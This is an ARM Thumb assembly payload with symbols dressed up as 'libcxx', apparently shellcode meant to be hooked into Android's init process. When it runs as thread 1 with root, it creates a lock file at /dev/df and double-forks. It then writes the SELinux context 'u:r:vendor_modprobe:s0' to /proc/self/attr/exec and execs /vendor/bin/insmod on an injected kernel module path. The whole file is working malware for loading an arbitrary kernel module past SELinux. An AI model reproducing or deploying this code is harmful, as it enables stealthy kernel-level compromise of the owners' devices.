    .syntax unified
    .thumb
    .section .data
    .balign 4

    .global libcxx_data
libcxx_data:
mutex_file:
    .asciz "/dev/df"
selinux_ctx:
    .asciz "u:r:vendor_modprobe:s0"
selinux_ctx_end:
attr_exec:
    .asciz "/proc/self/attr/exec"
exe_path:
    .asciz "/vendor/bin/insmod"
    .balign 4
ko_target:
    .space 64
    .balign 4
    .global libcxx_ko_target_off
libcxx_ko_target_off:
    .word ko_target - libcxx_data

    .balign 4
    .global libcxx_start
libcxx_start:
    push.w {r0-r12, lr}
    movw r7, #224                @ __NR_gettid
    svc #0
    cmp r0, #1
    bne.w libcxx_ret
    movs r7, #199                @ __NR_getuid32 (modern bionic syscall; 24 is obsolete and blocked by seccomp)
    svc #0
    cmp r0, #0
    bne.w libcxx_ret

    movs r0, #0
    subs r0, #100                @ AT_FDCWD
    adr.w r1, mutex_file
    movw r2, #0x00c0
    movt r2, #0x0008             @ O_CREAT|O_EXCL|O_CLOEXEC
    movs r3, #0
    movw r7, #322                @ __NR_openat
    svc #0
    cmp r0, #0
    blt.w libcxx_ret

    movs r0, #17                 @ SIGCHLD
    movs r1, #0
    movs r2, #0
    movs r3, #0
    movs r4, #0
    movs r7, #120                @ __NR_clone
    svc #0
    cmp r0, #0
    bne.w libcxx_ret             @ parent returns to caller

    movs r0, #17
    movs r1, #0
    movs r2, #0
    movs r3, #0
    movs r4, #0
    movs r7, #120
    svc #0
    cmp r0, #0
    bne.w libcxx_child_exit

    movs r0, #0
    subs r0, #100
    adr.w r1, attr_exec
    movs r2, #1                  @ O_WRONLY
    movs r3, #0
    movw r7, #322
    svc #0
    mov r4, r0
    mov r0, r4
    adr.w r1, selinux_ctx
    movs r2, #22
    movs r7, #4                  @ __NR_write
    svc #0

    mov r0, r4
    movs r7, #6                  @ __NR_close
    svc #0

    sub sp, sp, #12
    adr.w r0, exe_path
    str r0, [sp, #0]
    adr.w r0, ko_target
    str r0, [sp, #4]
    movs r0, #0
    str r0, [sp, #8]
    adr.w r0, exe_path
    mov r1, sp
    movs r2, #0
    movs r7, #11                 @ __NR_execve
    svc #0

libcxx_child_exit:
    movs r0, #0
    movs r7, #1                  @ __NR_exit
    svc #0

libcxx_ret:
    pop.w {r0-r12, lr}
    .balign 4
    .global libcxx_orig_insn
libcxx_orig_insn:
    .space 4
    .global libcxx_jmpback
libcxx_jmpback:
    .space 4

libcxx_end:
    .global libcxx_end
    .global libcxx_len
libcxx_len:
    .word libcxx_end - libcxx_data
